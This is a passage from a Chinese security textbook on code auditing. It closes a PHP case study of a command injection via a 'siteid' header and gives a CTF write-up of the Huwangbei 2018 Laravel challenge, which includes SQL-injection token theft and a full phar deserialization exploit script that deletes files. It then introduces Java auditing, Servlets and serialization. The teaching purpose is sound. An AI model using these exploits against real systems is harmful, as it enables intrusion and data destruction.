![](img/506531_1_En_10_Fig27_HTML.png)

图 10.27 php 代码

一般来说，如果有下载，就一定有上传。因此，通过反复试验，我们成功构造了上传控制器的路径 `./application/admin/controller/Upload.php`，并成功获取了源代码。通过审计源代码，我们发现了一个明显的任意文件写入漏洞，见图 10.28。

![](img/506531_1_En_10_Fig28_HTML.png)

图 10.28 php 代码



传入的参数受攻击者控制，后缀名通过正则表达式直接提取，未对后缀名的合法性进行任何判断，写入的内容也受攻击者控制，因此这是一个任意文件写入漏洞。然而，该控制器属于管理模块的一部分，需要先判断是否存在权限控制。审计发现该接口继承的控制器（见图 10.29）没有任何权限限制，因此可以直接调用。但是，在构造并发送消息后，显示的内容如图 10.30 所示。

![](img/506531_1_En_10_Fig29_HTML.png)

图 10.29

php 代码

![](img/506531_1_En_10_Fig30_HTML.png)

图 10.30

结果

错误的原因是 ThinkPHP 框架的伪静态路由设置，这可以通过任意文件下载漏洞的 URL 来确定。如前一节所述，如果 ThinkPHP5 在处理路由请求时发现该操作是静态路由，则需要通过静态路由访问该操作，否则会抛出错误，因此我们需要下载 `route.php` 来查找静态路由配置。对应的路径是 `./config/route.php`，`route.php` 的内容如下。

```php
$handler = opendir(CONF_PATH.'router');
$files = [];
while(($filename = readdir($handler)) ! == false) {
    if(pathinfo($filename, PATHINFO_EXTENSION) == 'php') {
        $files[] = 'route'.DS.str_replace(EXT, '', $filename);
    }
}
return $files;
```

其功能是遍历 `config/route` 目录中的 PHP 文件，真正的静态路由就在其中定义。由于不知道这些文件的名称，因此无法获取静态路由定义。ThinkPHP 框架通常有一些日志文件，位于 `runtime` 目录中，可能包含一些路径或相关内容。ThinkPHP 默认日志文件以时间命名，通过遍历日期，我们成功下载了 100 多个日志，但过滤日志内容后，我们没有找到任何关于 base64 数据上传功能的日志。我们只找到了几个模块和控制器，但通过下载相应的模块和控制器进行审计后，仍然找不到入侵网站的方法。由于只通过文件内容过滤提取了 URL 和文件路径，可能会遗漏一些信息，因此我尝试手动分析日志文件，然后其中一个日志文件的内容引起了我的注意，见图 10.31。

![](img/506531_1_En_10_Fig31_HTML.png)

图 10.31

日志

错误的原因是在 `Hook.php` 中执行 `exec()` 函数时存在未定义的常量。但是 `Hook.php` 中的 `exec()` 函数何时会被调用？这涉及 ThinkPHP 框架的行为扩展。根据错误报告，该网站有一个自定义行为，并且根据常量字符串推断该功能与日志记录有关。日志记录功能通常有写入操作和其他操作，因此我们可以尝试审计相应的源代码文件以查找其中的漏洞。通常，开发者会在 `tags.php` 中进行批量注册，这样更简单快捷，因此构造的路径是 `./config/tags.php`，我们成功找到了行为定义的源代码，其内容如图 10.32 所示，我们可以看到该网站有四个自定义行为类：`ConfigBehavior`、`SqlBehavior`、`LogBehavior` 和 `NGBehavior`。

![](img/506531_1_En_10_Fig32_HTML.png)

图 10.32

php 代码

通过上述命名空间继续构造文件的下载路径，以获取这 4 个类的代码。代码审计发现 `ConfigBehavior` 的功能是初始化配置，没有敏感操作；`SqlBehavior` 有一些执行 SQL 语句的操作，但 SQL 语句不可控。`NGBehavior` 类用于将错误日志发送到云平台，也没有敏感信息。但 `LogBehavior` 存在漏洞，代码如下。

```php
class LogBehavior {
    public function run(&$content) {
        SaveSqlMiddle::insertRecordToDatabase();
        FileLogerMiddle::write();
        $siteid = \think\Request::instance()->header('siteid');
        if ($siteid) {
            shell_exec("php recordlog.php {$siteid} > /dev/null 2>&1 &");
        }
    }
}
```

该类的实现非常简单：从请求头中获取 `siteid` 头，并将该值拼接到要执行的命令中，因此这是一个明显的命令执行漏洞。

那么如何触发该漏洞呢？由于 `LogBehavior` 类绑定到 `response_end`，这是 ThinkPHP 框架本身自带的一个标签，因此我们需要预先了解这些标签的含义。ThinkPHP 中所有内置标签定义如下

*   `app_init`：应用初始化标签。
*   `app_begin`：应用开始标签。
*   `module_init`：模块初始化标签。
*   `action_begin`：控制器开始标签。
*   `view_filter`：视图输出的过滤位。
*   `app_end`：应用结束标签。
*   `log_write`：日志写入方法标签。
*   `log_write_done`：日志写入完成标签（V5.0.10+）。
*   `response_send`：响应发送开始标签（V5.0.10+）。
*   `response_end`：响应发送结束标签（V5.0.1+）。

响应，因此对命令的执行没有限制。我们现在需要做的是在请求中设置 `siteid` 头，并插入要执行的命令。

以上就是案例一的全部内容，从任意文件下载漏洞到最终的远程命令执行漏洞，我省略了一些不太有用的代码审计片段（这实际上是最耗时的部分）。在实际的代码审计中，我们需要耐心细致地梳理代码，追踪到每一个可疑点，并且要足够熟悉相关框架，才能挖掘出高质量的漏洞！

##### CCTF 真题

护网杯 2018 中有一个经典的代码审计挑战，其源代码已经开源：`https://github.com/sco4x0/huwangbei2018_easy_laravel`。比赛期间，可以在 HTML 源代码中找到提示信息：`https://github.com/qqqqqqvq/easy_laravel`，你可以直接下载部分代码，通过审计代码不难发现该挑战基于 Laravel 框架。以下代码告诉我们管理员账户是如何生成的。

```php
$factory->define(App\User::class, function (Faker\Generator $faker) {
    static $password;
    return [
        'name' => '4uuu Nya',
        'email' => 'admin@qvq.im',
        'password' => bcrypt(str_random(40)),
        'member_token' => str_random(10)
    ];
});
```

不难发现管理员的电子邮件地址是 `admin@qvq.im`，密码是一个随机的 40 字节字符串，无法被爆破。



接着查看路由文件。

```php
Route::get('/', function () { return view('welcome'); });
Auth::routes();
Route::get('/home', 'HomeController@index');
Route::get('/note', 'NoteController@index')->name('note');
Route::get('/upload', 'UploadController@index')->name('upload');
Route::post('/upload', 'UploadController@upload')->name('upload');
Route::get('/flag', 'FlagController@showFlag')->name('flag');
Route::get('/files', 'UploadController@files')->name('files');
Route::post('/check', 'UploadController@check')->name('check');
Route::get('/error', 'HomeController@error')->name('error');
```

可以发现，只有 `NoteController` 不需要管理员权限，其对应的路由是 `"/note"`。源代码如下：

```php
public function index(Note $note){
    $username = Auth::user()->name;
    $notes = DB::select("SELECT * FROM 'notes' WHERE 'author'='{$username}'");
    return view('note', compact('notes'));
}
```

很容易看出，SQL 语句没有经过过滤，显然存在 SQL 注入漏洞，因此我们可以获取数据库中的任何信息，即使获取到密码，因为它是加密的，也无法破解。

```bash
php artisan make:auth
```

但在 Laravel 官方的 auth 扩展中，除了注册登录，还有密码重置功能，其用于重置密码的 `password_resets` token 存储在数据库中，因此利用 `NoteController` 中的 SQL 注入漏洞，可以获取 `password_resets` token 来重置管理员密码。

具体操作流程如下：输入管理员邮箱 `admin@qvq.im` 并点击重置密码按钮，数据库中的 `password_resets` 将会更新一个新的 token，之后将该 token 作为凭证调用 `/password/reset/token` 接口来重置管理员密码。首先我们可以利用注入获取 token，见图 10.33。然后我们可以修改密码，见图 10.34。

![](img/506531_1_En_10_Fig33_HTML.png)

图 10.33

利用注入获取 token

![](img/506531_1_En_10_Fig34_HTML.png)

图 10.34

修改密码页面

登录后台，访问 [`​49.​4.​78.​51:​32310/​flag`](http://49.4.78.51:32310/flag)。它没有返回任何 flag。因此我们需要深入研究 `FlagController`。

```php
public function showFlag() {
    $flag = file_get_contents('/th1s1s_F14g_2333333');
    return view('auth.flag')->with('flag', $flag);
}
```

Blade 模板渲染的结果与你看到的截然不同。如果你熟悉 Laravel 开发，可能遇到过这个问题：“即使更新了 Blade 模板，页面也没有显示出来”。这是由 Laravel 的模板缓存引起的。所以下一步是删除 flag 的模板缓存，缓存文件的名称由 Laravel 自动生成。其生成方式如下。

```php
/**
 * Get the path to the compiled version of a view.
 *
 * @param string $path
 * @return string
 */
public function getCompiledPath($path) {
    return $this->cachePath.'/'.sha1($path).' .php';
}
```

所以现在我们需要删除 Blade 缓存，但整个挑战的逻辑非常简单，除了 `UploadController` 控制器可以上传图片外，其他地方没有文件操作。然而，有一个方法引起了我的兴趣。

```php
public function check(Request $request) {
    $path = $request->input('path', $this->path);
    $filename = $request->input('filename', null);
    if($filename) {
        if(!file_exists($path . $filename)) {
            Flash::error('The disk file has been deleted, refresh the file list');
        }else{
            Flash::success('File valid');
        }
    }
    return redirect(router('files'));
}
```

`Path` 和 `filename` 没有经过过滤，因此我们可以利用 `file_exists` 来操作 phar 文件，这显然存在反序列化漏洞，所以现在的思路很清晰：phar 反序列化 → 文件操作删除或移除 → Laravel 重新渲染 Blade → 读取 flag。

通过查看 composer 引入的组件，我发现它们都是默认组件。因此我尝试在所有文件中搜索 `“unlink”`，发现 `unlink( )` 函数存在于 `Swift_ByteStream_TemporaryFileByteStream` 析构函数中，用于删除任何文件，见图 10.35。

![](img/506531_1_En_10_Fig35_HTML.png)

图 10.35

查找 unlink

具体的 pop 链构造此处不再赘述，利用代码如下。

```php
<?php
class Swift_ByteStream_AbstractFilterableInputStream {
    /**
     * Write sequence.
     */
    protected $sequence = 0;
    /**
     * StreamFilters.
     * @var Swift_StreamFilter[]
     */
    private $filters = [];
    /**
     * A buffer for writing.
     */
    private $writeBuffer = '';
    /**
     * Bound streams.
     * @var Swift_InputByteStream[]
     */
    private $mirrors = [];
}

class Swift_ByteStream_FileByteStream extends Swift_ByteStream_AbstractFilterableInputStream {
    // The internal pointer offset
    private $_offset = 0;
    // The path to the file
    private $_path;
    // The mode this file is opened in for writing
    private $_mode;
    // A lazy-loaded resource handle for reading the file
    private $_reader;
    // A lazy-loaded resource handle for writing the file
    private $_writer;
    // If magic_quotes_runtime is on, this will be true
    private $_quotes = false;
    // If stream is seekable true/false, or null if not known
    private $_seekable = null;

    /**
     * Create a new FileByteStream for $path.
     * @param string $path
     * @param boo | $writable if true
     */
    public function __construct($path, $writable = false) {
        $this->_path = $path;
        $this->_mode = $writable ? 'w+b' : 'rb';
        if (function_exists('get_magic_quotes_runtime') && @get_magic_quotes_runtime() == 1) {
            $this->_quotes = true;
        }
    }

    /**
     * Get the complete path to the file.
     * @return string
     */
    public function getPath() {
        return $this->_path;
    }
}

class Swift_ByteStream_TemporaryFileByteStream extends Swift_ByteStream_FileByteStream {
    public function __construct() {
        $filePath="/usr/share/nginx/html/storage/framework/views/34e41df0934a75437873264cd28e2d835bc38772.php";
        parent::__construct($filePath, true);
    }

    public function __destruct() {
        if (file_exists($this->getPath())) {
            @unlink($this->getPath());
        }
    }
}

$obj = new Swift_ByteStream_TemporaryFileByteStream();
$p = new Phar('. /1.phar', 0);
$p->startBuffering();
$p->setStub('GIF89a<?php __HALT_COMPILER(); ? >');
$p->setMetadata($obj);
$p->addFromString('1.txt', 'text');
$p->stopBuffering();
rename('. /1.phar', '1.gif');
? >
```

然后上传图片，在检查图片时触发反序列化以删除缓存的模板文件，接着访问 flag 路由获取 flag，见图 10.36。

![](img/506531_1_En_10_Fig36_HTML.png)

图 10.36

获取 flag

然而，该问题也可以通过 RCE 漏洞解决，你可以下载代码进行代码审计练习。

## 10.2 Java 代码审计

### 10.2.1 学习经验

Java 对于 CTF Web 方向的选手来说，永远是“最熟悉的陌生人”。不熟悉在于 Java 庞大的结构和复杂的特性常常让人望而却步，不愿去研究一门不那么“简单直观”的语言。熟悉则在于当今市场上绝大多数 Web 框架或多或少都基于 Java Web 设计模式，并且我们在现实世界渗透测试中遇到的许多环境都是 Java Web 环境，而非 PHP 或.NET 等。在本节中，我将分享一些从零开始学习 Java 代码审计的经验，希望能对你们有所帮助。

1.  如何入门

我学习 Java 审计纯粹靠两个字：“挣扎”和“奋斗”。



近年来，各大安全论坛上关于 Java 安全的文章数量正在增加。可供参考的信息也越来越多。这些信息对于学习 Java 安全非常有帮助。然而，当我刚开始接触 Java 安全时，相关的文章比现在少得多，其他类型的信息也非常少，因此从零开始构建知识体系确实付出了很多努力。这个过程完全依赖于“挣扎”和“奋斗”，只能硬着头皮去分析代码。

许多人在开始学习 Java 代码审计之前，通常会陷入一个误区。他们认为必须先学完 Java 才能开始审计 Java 代码。从某种意义上说，这没有错，但长期、枯燥的 Java 学习过程可能会扼杀审计的热情，导致许多人半途而废。作者对此问题的看法是“先做，然后才知道”，即“在实践中学习”。如果你在开始学习 Java 代码审计时，被要求从头到尾阅读一本厚厚的 Java 开发入门书籍，即使你能读完，你通常也不知道读到的东西能用来做什么。而当你分析时，你会意识到仅仅通过阅读书籍学到的东西太过无用和空洞，你甚至不知道在实际场景中从何入手。因此，我建议初学者先阅读和理解 Java 代码，然后直接开始分析它，并尝试解决遇到的任何问题，学习不懂的地方，然后在通过学习尝试解决相应问题后进行总结，这是一种高效的学习方式。

在尝试开始 Java 审计分析时，一定有很多人遇到了很多开发环境问题，因为他们对 Java 开发不熟悉，不确定如何配置开发环境。他们经常遇到诸如如何使用 Maven 构建项目、如何将项目部署到 Tomcat 并启动、如何反编译 JAR 包查看源代码、如何进行动态调试等问题。不要被这些“坑”吓倒。只要你自己解决了这些问题，你就不会再踩到它们。所以你必须保持稳定的心态，通过查阅资料或其他方法慢慢理解它们。这就是我们学习 Java 的方式，慢工出细活，这能让这杯“咖啡”越来越香。

##### 入门

在你踩过一定数量的、看似与 Java 安全无关的开发环境配置“陷阱”后，“漫长旅程”的第一步就已经开始了。接下来你需要做的是复现和分析大量公开的漏洞。高质量的漏洞分析是提升技能最简单、最直接的方式，而 Java 审计非常依赖知识积累，所以如果你没有一步步调试和分析过，很难知道为什么可以那样做，因此建议尽可能多地分析像 Struts2、Jenkins 等大型开源项目中的漏洞，并学习一些利用链，例如分析 ysoserial 中的反序列化利用链、JNDI 利用流程等。在分析过程中提出问题，尽力解释漏洞的整个调用链，并尝试编写自己的利用代码。在进行大量漏洞分析工作的同时，重要的是要让你的思维从过于详细的执行流程中跳出来，从整体上思考框架是如何实现流程的、框架内部发生了什么，以及你是否能解释执行流程的每一步。这样，你将逐渐了解框架的设计模式。最简单的说明方式是，如果你能理解 Struts2 框架的执行流程。一旦你能够独立进行漏洞分析，你可能想尝试及时分析最新爆发的漏洞，并通过广泛的漏洞分析逐步加深对 Java 审计的理解。这就是入门之道。

##### 进一步学习

我相信，此时，凭借你积累的知识，你会逐渐发现你分析过的漏洞似乎有某种特定的模式或关联，你会觉得自己越来越差，那么恭喜你，你终于“踏上了一场无望的冒险”。

这时，你可以开始深入研究一些 Java 运行时机制和设计模式。在追寻那种特定关联的路上，你会开始深入研究诸如 Java 动态代理、Java 类加载机制等知识，它们就像树的根，无论使用什么框架都会用到。有了这些基础，当你分析框架源代码时，你会更清楚自己身在何处、正在做什么。

这个过程会反复进行，无论是利用漏洞还是发现漏洞。量变引起质变，这对于 Java 研究同样适用。

### 10.2.2 环境配置

推荐使用`IntelliJ IDEA`作为开发环境配置和代码查看的常用工具，它可以用于调试源代码、软件包和远程程序。要使用 IDEA 创建新的测试项目，只需选择`File → New → Project`菜单命令（见图 10.37），在弹出的对话框中，选择`sdk`，即你安装 Java 的路径（见图 10.38），然后点击 Next 按钮。这里我可能只选择“hello world”项目进行演示（见图 10.39），它只是一个 Main 类，输出“hello world”。指定项目路径，并输入项目名称，见图 10.40，生成的界面如图 10.41 所示。

![IDEA 菜单](img/506531_1_En_10_Fig37_HTML.png)

*图 10.37 IDEA 菜单*

![你安装 Java 的路径](img/506531_1_En_10_Fig38_HTML.png)

*图 10.38 你安装 Java 的路径*

![选择“hello world”项目进行演示](img/506531_1_En_10_Fig39_HTML.png)

*图 10.39 选择“hello world”项目进行演示*

![指定项目路径，并输入项目名称](img/506531_1_En_10_Fig40_HTML.png)

*图 10.40 指定项目路径，并输入项目名称*

![结果](img/506531_1_En_10_Fig41_HTML.png)

*图 10.41 结果*

如果你想引入依赖包，可以直接在测试目录中创建一个名为`libs`的新目录，将依赖的 JAR 包放入其中，然后在项目设置中配置依赖目录（见图 10.42 和 10.43），然后选择`libs`目录（你可以新建一个），见图 10.44。

![设置过程](img/506531_1_En_10_Fig42_HTML.png)

*图 10.42 设置过程*

![设置过程](img/506531_1_En_10_Fig43_HTML.png)

*图 10.43 设置过程*

![设置过程](img/506531_1_En_10_Fig44_HTML.png)

*图 10.44 设置过程*

此时，你可以调试一些程序，将所有 JAR 包放入`libs`目录，并配置调试信息，见图 10.45 和 10.46。选择合适的服务器配置或直接指定 JAR 包，其详细配置信息需要自行查阅。

![设置过程](img/506531_1_En_10_Fig45_HTML.png)

*图 10.45 设置过程*



![](img/506531_1_En_10_Fig46_HTML.png)

图 10.46

设置过程

也就是说，如果你想调试一个 WebLogic 漏洞，你需要将所有 WebLogic JAR 包导入到`libs`文件夹中，配置调试信息并设置断点。然后，你可以通过点击 IDEA 右上角的“debug”按钮开始调试。

一些常用的快捷键（适用于 Windows）如下。

*   `F4`，变量和函数跟踪。

*   `Ctrl+H` 查看继承关系。

*   `Ctrl+Shift+N` 在当前项目中查找文件。

### 10.2.3 反编译工具

1.  Fernflower

    `Fernflower`是 IDEA 内置的反编译器，它对代码友好并具有图形用户界面，如需更多信息，请查看 https://the. bytecode.club/showthread.php?tid=5。基本命令如下。

    ```
    java -jar fernflower.jar jarToDecompile.jar decomp/
    ```

    其中`jarToDecompile.jar`代表要反编译的 JAR 包，`decomp`代表存储反编译结果的目录。

2.  JD-GUI

    Java 反编译器也是一款被许多安全从业者认可的反编译工具，具有图形界面，参见图 10.47。选择“File → Open File”菜单命令，然后选择需要反编译的 JAR 和 WAR 文件，如图 10.48 所示。

    ![](img/506531_1_En_10_Fig47_HTML.png)

    图 10.47

    设置过程

    ![](img/506531_1_En_10_Fig48_HTML.png)

    图 10.48

    选择需要反编译的 JAR 和 WAR 文件

### 10.2.4 Servlet 简介

`Servlet`是由 Sun Microsystems 开发的一个组件规范（用于服务器的 Java 应用程序），旨在扩展 Web 的服务器功能，具有平台和协议无关性，能够生成动态网页，充当客户端请求（Web 浏览器或其他 HTTP 客户端）和服务器响应（数据库或 HTTP 服务器上的应用程序）之间的中间层。

代表 Java Web 的脚本语言是`JSP`，但 Java 虚拟机只会解析类文件，那么`JSP`脚本是如何运行的呢？这涉及到`JSP`与`Servlet`的连接，`JSP`在被 Web 容器编译和解释后是`Servlet`的子类，`JSP`更擅长页面显示功能，而`Servlet`更擅长后端逻辑控制。

1.  Servlet 生命周期

    Java Web 生命周期的基础建立在 Servlet 生命周期之上，这是最简单的`JSP`项目和使用 MVC 设计模式（例如 Spring MVC）的 Web 框架的核心。理解 Servlet 生命周期有助于我们更好地理解 Java Web 上访问请求的执行流程。

    服务器收到客户端的请求后，Web 容器会调用一个`Servlet`。首先，Web 容器检查客户端请求指定的`Servlet`是否已加载（访问特定`Servlet`的路径可以在`web.xml`中配置），如果尚未加载，则通过调用`Servlet`的`init()`函数来加载并初始化`Servlet`。如果已加载，则会创建一个新的`Servlet`对象，并将请求封装为`HttpServletRequest`，将响应服务器返回的内容封装为`HttpServletResponse`。`HttpServletRequest`和`HttpServletResponse`作为参数传递以调用`service()`函数，之后 servlet 实现处理请求的逻辑，直到 Web 容器停止或重启。此过程的大致生命周期为：`init()` → `service()` → `destroy()`。

    `Servlet`定义了两个默认实现类：`GenericServlet`和`HttpServlet`，它们是`GenericServlet`的子类，专门用于处理 HTTP 请求。）函数实现来确定用户的请求类型。如果客户端的请求类型是 GET，则调用`doGet()`函数；如果是 POST，则调用`doPost()`函数。只需实现`do*`函数即可实现逻辑控制。

    代表 Java Web 的脚本语言是`JSP`，但 Java 虚拟机只会解析类文件，那么`JSP`脚本是如何解析的呢？这涉及到`JSP`与`Servlet`的连接，`JSP`在被 Web 容器编译和解释后是`Servlet`的子类，`JSP`更擅长页面显示功能，而`Servlet`更擅长后端逻辑控制。

    Java Web 生命周期的基础建立在 Servlet 生命周期之上，这是最简单的`JSP`项目和使用 MVC 设计模式（例如 Spring MVC）的 Web 框架的核心。理解 Servlet 生命周期有助于我们更好地理解 Java Web 上访问请求的执行流程。

    服务器收到客户端的访问请求后，Web 容器会调用`Servlet`。首先，Web 容器检查客户端请求指定的`Servlet`是否已加载（可以根据`web.xml`配置`Servlet`的访问路径），如果尚未加载，则通过调用`Servlet`的`init()`函数来加载并初始化`Servlet`。`HttpServletRequest`和`HttpServletResponse`作为参数传递。`service()`函数被提供给 servlet 调用，之后 servlet 对消息请求进行一些逻辑控制，直到 Web 容器停止或重启。此过程的大致生命周期为：`init()` → `service()` → `destroy()`。

    `GenericServlet`和`HttpServlet`。其中，`HttpServlet`是`GenericServlet`的子类，专门用于处理 HTTP 请求。通常，开发者不需要重写`service()`函数，因为`service()`只实现了如何确定请求类型并调用相应方法，不包含任何业务代码。如果客户端的请求类型是 GET，则调用`doGet()`函数；如果是 POST，则调用`doPost()`函数。开发者只需实现`do*`函数即可实现逻辑控制。

2.  Servlet 部署

    首先，我们用以下代码实现一个 servlet 子类。

    ```java
    import java.io.*;
    import javax.servlet.*;
    import javax.servlet.http.*;

    public class HelloWorld extends HttpServlet {
        private String message;

        public void init() throws ServletException {
            System.out.println("initial");
        }

        public void doGet(HttpServletRequest request, HttpServletResponse response)
                throws ServletException, IOException {
            response.setContentType("text/html");
            PrintWriter out = response.getWriter();
            out.println("<h1>HellowWorld</h1>");
        }

        public void destroy() {
            System.out.println("destroy");
        }
    }
    ```

    当 servlet 初始化时，它会输出一个 initial。当服务器停止（销毁）时，服务器端会输出一个 destroy。当客户端浏览器访问该网页时，它会返回一个包含`HellowWorld`字符串的页面。

    现在你可以使用 IDEA 将`Servlet`部署到 Tomcat（详情请参考相关文献）。但此时我们仍然无法访问这个`Servlet`。与 PHP 语言不同，只需将要解析的 PHP 文件放入 Web 目录即可。你还需要配置`Servlet`的访问路径。配置文件名为`web.xml`，路径在`WEB-INF`中。

    ```xml
    <web-app>
        <servlet>
            <servlet-name>HelloWorld</servlet-name>
            <servlet-class>HelloWorld</servlet-class>
        </servlet>
        <servlet-mapping>
            <servlet-name>HelloWorld</servlet-name>
            <url-pattern>/HelloWorld</url-pattern>
        </servlet-mapping>
    </web-app>
    ```

    将上面显示的代码写入`web.xml`，然后浏览`http://localhost:8080/HelloWorld`即可访问该`Servlet`。

### 10.2.5 序列化简介

Java 实现序列化机制的工具是`Serializable`，它将 Java 对象以有序格式或字节序列持久化，序列化数据包含对象的类型和属性值。



如果我们已经序列化了一个对象，那么可以根据对象类型和指定格式读取并反序列化该序列化信息，最终获得对象在序列化时的状态。

“持久化”意味着对象的“生命周期”不依赖于程序是否正在执行；它在程序的每次调用期间都存在或“存活”。通过将对象序列化、写入磁盘，并在程序再次调用时恢复该对象，可以实现间接的“持久化”效果。

`Serializable` 工具的简要描述如下。

*   对象的序列化非常简单，只要对象实现了 `Serializable` 接口。

*   序列化的对象可以是基本数据类型、集合或其他对象。

*   用 `transient`、`static` 关键字修饰的属性不会被序列化。

*   当父类不可序列化时，要求父类中存在无参构造函数。

相关的接口和类如下：`java.io.Serializable`、`java.io.Externalizable` // 此接口需要实现 `writeExternal` 和 `readExternal` 函数来控制序列化。`ObjectOutput`、`ObjectInput`、`ObjectOutputStream`、`ObjectInputStream`。

序列化的步骤如下。

```java
// 首先创建 OutputStream 对象。
OutputStream outputStream = new FileOutputStream("serial");
// 将其封装为 ObjectOutputStream 对象。
ObjectOutputStream objectOutputStream = new ObjectOutputStream(outputStream);
// 之后调用 writeObject() 即可完成对象的序列化并将其发送到 OutputStream。
objectOutputStream.writeObject(Object); // Object 指代任何对象。
// 最后，关闭资源。
objectOutputStream.close(), outputStream.close();
```

反序列化的步骤如下。

```java
// 首先创建一些 InputStream 对象。
InputStream inputStream= new FileInputStream("serial ")
// 将其封装在 ObjectInputStream 对象中。
ObjectInputStream objectInputStream= new ObjectInputStream(inputStream);
// 之后，只需调用 readObject() 即可反序列化对象。
objectInputStream.readObject();
// 最后，关闭资源。
objectInputStream.close(), inputStream.close();
```

##### Serializable 接口示例

通常，如果一个类继承了 `Serializable` 接口，意味着该类本身及其子类都可以使用 JDK 进行序列化。例如。

```java
import java.io.*;
public class SerialTest {
    public static class UInfo implements Serializable{
        private String userName;
        private int userAge;
        private String userAddress;
        public String getUserName() { return userName; }
        public int getUserAge() { return userAge; }
        public String getUserAddress() { return userAddress; }
        public void setUserName(String userName) { this.userName = userName; }
        public void setUserAge(int userAge) { this.userAge = userAge; }
        public void setUserAddress(String userAddress) { this.userAddress = userAddress; }
    }
    public static void main(String[] arg) throws Exception{
        UInfo userInfo = new UInfo();
        userInfo.setUserAddress("chengdu");
        userInfo.setUserAge(21);
        userInfo.setUserName("orich1");
        OutputStream outputStream = new FileOutputStream("serial");
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(outputStream);
        objectOutputStream.writeObject(userInfo);
        objectOutputStream.close();
        outputStream.close();
        InputStream inputStream= new FileInputStream("serial ");
        ObjectInputStream objectInputStream= new ObjectInputStream(inputStream);
        UInfo unserialUinfo = (UInfo) objectInputStream.readObject();
        objectInputStream.close();
        inputStream.close();
        System.out.println("userinfo:");
        System.out.println("uname: " + unserialUinfo.getUserName());
        System.out.println("uage: " + unserialUinfo.getUserAge());
        System.out.println("uaddress: " + unserialUinfo.getUserAddress());
    }
}
```

输出结果如下。

```
userinfo:
uname: orich1
uage: 21
uaddress: chengdu
```

在项目目录中会生成一个序列文件，其内容就是序列化后的数据。

##### Externalizable 接口

除了 `Serializable` 接口，Java 还提供了另一个序列化接口 `Externalizable`，它继承自 `Serializable` 接口，但有两个抽象函数：`writeExternal` 和 `readExternal`。开发者需要实现这两个函数来控制反序列化的逻辑。如果未实现函数控制逻辑，那么目标序列化类的属性值在类初始化后将是默认值。

请注意，当使用 `Externalizable` 接口进行序列化时，对该对象的读取操作会调用目标序列化类的无参构造函数来创建一个新对象，然后用序列化数据填充该对象的属性。因此，实现 `Externalizable` 接口的类必须提供一个用 public 修饰的无参构造函数。

##### serialVersionUID

目标序列化类有一个隐藏属性。

```java
private static final long serialVersionUID
```

当 Java 虚拟机判断是否允许反序列化数据时，不仅取决于类路径和函数代码是否相同，还取决于两个类的 `serialVersionUID` 是否相同。

`serialVersionUID` 在不同的编译器中可能有不同的值，开发者也可以在目标序列化类本身中提供固定值。在提供固定 `serialVersionUID` 的情况下，只要序列化数据中的 `serialVersionUID` 与程序中目标序列化类的 `serialVersionUID` 相同，就可以成功反序列化。如果未给出 `serialVersionUID` 的固定值，那么编译器将根据类文件的内容通过某种算法生成其值（一个基于包名、类名、继承关系、非私有函数和属性以及参数、返回值等许多因素计算得出的唯一值的 64 位复杂哈希字段）。因此，您可能会在不同的开发环境中得到不同的 `serialVersionUID`，从而导致反序列化失败。由于同样的原因，更改目标类中的代码也可能影响生成的 `serialVersionUID` 值，在这种情况下，程序将抛出 `java.io.InvalidClassException`，并指出 `serialVersionUID` 的差异。

为了提高 `serialVersionUID` 的独立性和确定性，建议在目标序列化类中通过显式赋值来定义 `serialVersionUID`。

显式定义 `serialVersionUID` 可以通过两种方式完成：(i) 在某些情况下，您希望不同版本的类在序列化时兼容，因此需要确保不同版本的类具有相同的 `serialVersionUID`；(ii) 在某些情况下，您不希望不同版本的类在序列化时兼容，因此需要确保不同版本的类具有不同的 `serialVersionUID`。

当我们为反序列化漏洞构建利用链时，也需要注意 `serialVersionUID` 的变化，这可能会以某种方式影响 Gadget，例如在 CVE-2018-14667（RichFaces 框架任意代码执行漏洞）中。解决这个问题的方法很简单：在构建 Gadget 时，覆盖 `serialVersionUID` 已更改的类，并将其指定为目标环境中的 `serialVersionUID` 值。

###### 反序列化漏洞

###### 漏洞概述

###### 漏洞背景



2015 年 11 月 6 日，FoxGlove Security 安全团队的`@breenmachine`发布了一篇长篇博客，详细描述了一个利用 Java 反序列化和 Apache Commons Collections 基础类库实现远程命令执行的真实案例。该漏洞波及多个主流 Java Web 服务器，影响范围覆盖 WebLogic、WebSphere、JBoss、Jenkins 和 OpenNMS 的最新版本。值得注意的是，Gabriel Lawrence 和 Chris Frohoff 早在近 10 个月前的 AppSecCali 会议上就已提出过此漏洞的利用思路。

###### 漏洞分析

该漏洞的成因在于：当 Java 程序对不可信数据进行反序列化时，攻击者可注入精心构造的恶意序列化数据，使反序列化过程产生非预期的执行流，从而达到恶意攻击的目的。

序列化是将对象转换为字节序列（即可存储或传输的形式）的过程。反序列化则是序列化操作的逆过程，它将序列化获得的字节流还原为对象。

要利用反序列化漏洞，攻击者首先需要构造恶意序列化数据，然后让程序对该数据进行反序列化，接着利用程序的正常解析逻辑控制程序执行行为，最终实现调用恶意函数的目的。

不仅 Java 存在反序列化相关漏洞，其他语言也存在类似问题，例如 PHP 反序列化漏洞等。尽管不同语言中此类漏洞的名称可能不同，但其背后的原理是相通的：序列化可视为数据的“打包”过程，反序列化则是数据的“解包”过程。在“解包”过程中，应用程序会处理用户提供的“打包”数据，然后将其“解包”呈现给用户。这里的用户不仅指自然人，也包括任何使用该应用程序的操作者。如果“解包”过程涉及动态函数调用等灵活操作，就可能改变原有的执行流程，从而实现恶意攻击效果。Java 反序列化漏洞并非自 2015 年才出现，而是长期存在的问题。2015 年公开的利用方式之所以影响巨大，是因为该利用链存在于一个广为人知的第三方依赖库中，因此影响了绝大多数应用程序。同理，如果某个官方 Python 库中存在利用漏洞，也会影响众多 Python 应用程序。

序列化与反序列化过程本是为了便于数据传输而设计，只要反序列化过程接收恶意数据作为输入，就能实现攻击效果。这个过程可以理解为：A 和 B 的电脑都没有病毒，A 想用 U 盘复制文件给 B，如果 U 盘落入不法分子手中，攻击者就可能在文件中植入病毒。当 B 使用这些文件时，其电脑就可能被入侵！许多过程也可视为序列化与反序列化过程，例如使用 Photoshop 绘图，完成后需要保存为文件，这就是序列化过程；下次打开文件时，则调用反序列化过程。文件就是需要传输或存储的数据，而操作这些数据的代码就是“打包”或“解包”操作。

###### 漏洞特征

Java 提供了多种序列化与反序列化工具，例如：

*   JDK 自带的`Serializable`接口。
*   `fastjson`和`Jackson`是知名的 JSON 序列化工具。
*   `xmldecoder`和`xstream`是知名的 XML 序列化工具。

以下章节仅针对 JDK 内置的可序列化接口进行说明。

###### 漏洞入口点

